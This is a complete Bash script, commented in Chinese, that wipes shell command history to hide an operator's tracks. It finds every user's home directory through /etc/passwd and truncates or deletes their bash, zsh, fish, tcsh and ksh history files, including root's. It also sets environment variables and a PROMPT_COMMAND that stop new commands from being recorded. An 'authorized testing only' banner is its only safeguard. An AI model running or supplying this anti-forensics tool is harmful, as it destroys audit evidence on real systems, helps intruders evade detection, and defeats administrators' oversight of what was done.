#!/bin/bash
# ============================================================
# Shell 历史记录清理
# 用途: 清除各种 shell 的命令历史记录，减少操作痕迹
# 警告: 仅用于授权安全测试
# ============================================================

set -euo pipefail

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

log_info()  { echo -e "${GREEN}[+]${NC} $*"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $*"; }
log_error() { echo -e "${RED}[-]${NC} $*"; }
log_step()  { echo -e "[*] $*"; }

# ============================================================
# 检测当前和系统中所有 shell 类型
# ============================================================
detect_shells() {
    log_step "检测系统中的 shell 类型..."
    local shells=()

    local current_shell
    current_shell=$(basename "${SHELL:-/bin/sh}")
    log_info "当前 shell: ${current_shell}"

    if [ -r /etc/passwd ]; then
        while IFS=: read -r _ _ _ _ _ _ shell_path; do
            local sname
            sname=$(basename "$shell_path")
            if [[ ! " ${shells[*]:-} " =~ " ${sname} " ]]; then
                shells+=("$sname")
            fi
        done < /etc/passwd
    fi

    for sh in bash zsh sh fish tcsh csh ksh; do
        if command -v "$sh" &>/dev/null; then
            if [[ ! " ${shells[*]:-} " =~ " ${sh} " ]]; then
                shells+=("$sh")
            fi
        fi
    done

    log_info "检测到的 shell: ${shells[*]:-none}"
    echo "${shells[*]}"
}

# ============================================================
# 清理 Bash 历史
# ============================================================
clean_bash() {
    log_step "清理 Bash 历史记录..."

    local bash_files=("$HOME/.bash_history" "$HOME/.bash_eternal_history" "/root/.bash_history")

    if [ -r /etc/passwd ]; then
        while IFS=: read -r user _ uid _ _ home _; do
            if [ -n "$home" ] && [ -d "$home" ]; then
                bash_files+=("${home}/.bash_history")
            fi
        done < /etc/passwd
    fi

    for hist_file in "${bash_files[@]}"; do
        if [ -f "$hist_file" ]; then
            log_info "处理: ${hist_file}"
            : > "$hist_file" 2>/dev/null || {
                log_warn "无法截断 ${hist_file}，尝试删除..."
                rm -f "$hist_file" 2>/dev/null || true
            }
            log_info "已清理: ${hist_file}"
        fi
    done

    # 当前 session 的处理
    log_step "清除当前 bash session 历史..."
    export HISTFILE=/dev/null
    export HISTSIZE=0
    export HISTFILESIZE=0
    export HISTCONTROL=ignoreboth

    history -c 2>/dev/null || true
    history -w /dev/null 2>/dev/null || true

    export PROMPT_COMMAND="history -c; history -w /dev/null 2>/dev/null"
    unset HISTFILE 2>/dev/null || true

    log_info "Bash 历史清理完成"
}

# ============================================================
# 清理 Zsh 历史
# ============================================================
clean_zsh() {
    log_step "清理 Zsh 历史记录..."

    local zsh_files=("$HOME/.zsh_history" "$HOME/.zhistory" "$HOME/.zsh_sessions")

    if [ -r /etc/passwd ]; then
        while IFS=: read -r user _ uid _ _ home _; do
            if [ -n "$home" ] && [ -d "$home" ]; then
                zsh_files+=("${home}/.zsh_history" "${home}/.zhistory")
            fi
        done < /etc/passwd
    fi

    for hist_file in "${zsh_files[@]}"; do
        if [ -f "$hist_file" ]; then
            log_info "处理: ${hist_file}"
            : > "$hist_file" 2>/dev/null || rm -f "$hist_file" 2>/dev/null || true
            log_info "已清理: ${hist_file}"
        fi
        if [ -d "$hist_file" ]; then
            rm -rf "$hist_file"/* 2>/dev/null || true
            log_info "已清理目录: ${hist_file}"
        fi
    done

    export HISTFILE=/dev/null
    export HISTSIZE=0
    export SAVEHIST=0
    unset HISTFILE 2>/dev/null || true
    fc -p 2>/dev/null || true

    log_info "Zsh 历史清理完成"
}

# ============================================================
# 清理其他 Shell 历史
# ============================================================
clean_other_shells() {
    log_step "清理其他 shell 历史记录..."

    # Fish shell
    local fish_files=("$HOME/.local/share/fish/fish_history")
    if [ -r /etc/passwd ]; then
        while IFS=: read -r user _ uid _ _ home _; do
            [ -n "$home" ] && [ -d "$home" ] && fish_files+=("${home}/.local/share/fish/fish_history")
        done < /etc/passwd
    fi
    for f in "${fish_files[@]}"; do
        [ -f "$f" ] && { : > "$f" 2>/dev/null || rm -f "$f" 2>/dev/null; log_info "已清理 fish: ${f}"; }
    done

    # Tcsh / Csh
    local sh_files=("$HOME/.history")
    if [ -r /etc/passwd ]; then
        while IFS=: read -r user _ uid _ _ home _; do
            [ -n "$home" ] && [ -d "$home" ] && sh_files+=("${home}/.history")
        done < /etc/passwd
    fi
    for f in "${sh_files[@]}"; do
        [ -f "$f" ] && { : > "$f" 2>/dev/null || rm -f "$f" 2>/dev/null; log_info "已清理 history: ${f}"; }
    done

    # Ksh
    local ksh_files=("$HOME/.sh_history")
    if [ -r /etc/passwd ]; then
        while IFS=: read -r user _ uid _ _ home _; do
            [ -n "$home" ] && [ -d "$home" ] && ksh_files+=("${home}/.sh_history")
        done < /etc/passwd
    fi
    for f in "${ksh_files[@]}"; do
        [ -f "$f" ] && { : > "$f" 2>/dev/null || rm -f "$f" 2>/dev/null; log_info "已清理 ksh: ${f}"; }
    done

    log_info "其他 shell 历史清理完成"
}

# ============================================================
# 设置防记录环境变量
# ============================================================
set_no_record_env() {
    log_step "设置防记录环境变量..."

    export HISTFILE=/dev/null
    export HISTSIZE=0
    export HISTFILESIZE=0
    export HISTCONTROL=ignoreboth:erasedups
    export SAVEHIST=0
    export HISTIGNORE="*"

    log_info "防记录环境变量已设置"
}

# ============================================================
# 主函数
# ============================================================
main() {
    echo "============================================"
    echo "  Shell 历史记录清理工具"
    echo "  仅用于授权安全测试"
    echo "============================================"
    echo ""

    local mode="${1:-auto}"

    case "$mode" in
        auto)
            set_no_record_env
            local shells
            shells=$(detect_shells)
            echo ""

            for shell in $shells; do
                case "$shell" in
                    bash)     clean_bash ;;
                    zsh)      clean_zsh ;;
                    fish|tcsh|csh|ksh) clean_other_shells ;;
                esac
            done
            ;;
        bash)    set_no_record_env; clean_bash ;;
        zsh)     set_no_record_env; clean_zsh ;;
        other)   set_no_record_env; clean_other_shells ;;
        all)
            set_no_record_env
            clean_bash
            clean_zsh
            clean_other_shells
            ;;
        *)
            echo "用法: $0 [auto|bash|zsh|other|all]"
            exit 1
            ;;
    esac

    echo ""
    log_info "历史记录清理操作完成"
}

main "$@"
